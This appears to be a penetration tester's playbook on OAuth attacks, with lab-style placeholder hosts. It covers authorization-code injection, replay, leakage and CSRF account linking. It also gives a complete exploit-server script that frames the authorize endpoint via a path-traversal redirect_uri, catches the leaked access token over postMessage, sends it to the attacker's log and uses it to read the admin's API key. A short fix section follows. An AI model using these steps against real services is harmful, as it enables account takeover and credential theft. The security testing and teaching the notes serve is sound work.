# OAuth authorization-code injection & access-token theft (deep)

> Sources: PortSwigger "Hidden OAuth attack vectors" + OAuth labs, HackTricks, RFC 9700
> §4.2, CVE-2026-32245 (Tinyauth code binding). Janus: `code_binding`, `lifecycle`, `authn_bypass`,
> extension fragment read. Needs the exploit server + victim for delivery.

## A. Authorization-code attacks (code flow)

### Code injection / not bound to client (CVE-2026-32245 class)
The token endpoint doesn't bind the `code` to the client/session that requested it.
- Capture a fresh victim/attacker `code` at `/oauth-callback?code=...`.
- Exchange it at `/token` with a **different** `client_id`, or inject it into another
  user's pending session → you obtain tokens for a code you didn't own.

### Code replay / single-use
Submit the same `code` to `/token` twice (or from a different IP/session). Second `200` =
replayable. `invalid_grant` on second use = correct.

### Code leakage
- `code` in the `Referer` when the callback page loads third-party resources.
- `code` in logs / browser history (it's in the URL). Steal via referer-leaking image/link.

### Forced linking (CSRF, no state) → see oauth-mixup-linking
Capture an **unused** attacker `code` (intercept and drop `GET /oauth-linking?code=...`),
CSRF the victim to that URL → your identity links to their account.

## B. Access-token theft (implicit flow, `response_type=token`)
Token arrives in the `#fragment` — never sent to the server, so the proxy can't see it, but
JS (and the Janus extension) can.

### Via a "proxy page" (PortSwigger lab class)
1. `redirect_uri` loosely validated → point it (path traversal) at an on-domain page that
   reflects `location.hash`, e.g. `/oauth-callback/../post/comment/comment-form`.
2. That page does `parent.postMessage(location.href, '*')` — it leaks the fragment.
3. Exploit on the exploit server:
   ```html
   <script>
   window.addEventListener('message', e => {
     if (e.data && e.data.type === 'onload') fetch('/' + encodeURIComponent(e.data.data));
   });
   </script>
   <iframe src="https://OAUTH/auth?client_id=CID&redirect_uri=https://LAB/oauth-callback/../post/comment/comment-form&response_type=token&nonce=1&scope=openid%20profile%20email"></iframe>
   ```
4. Deliver to victim → read the access log → `#access_token=...`.
5. Use it: `GET https://OAUTH/me` with `Authorization: Bearer <token>` → admin email + apikey.

### Via open redirect / XSS
Chain an allowed-host open redirect or DOM-XSS to exfiltrate the fragment to attacker.

## Signals
Tokens obtained for a code you didn't request; or the victim's `#access_token` landing in
your exploit-server access log; `/me` returns the victim's identity.

## Tools
Burp, exploit server, Janus `code_binding` + extension (reads fragment the proxy can't).

## Fix
Bind the code to client+redirect_uri+PKCE verifier; single-use + short expiry; exact
redirect_uri; prefer code+PKCE over implicit; validate `state`.
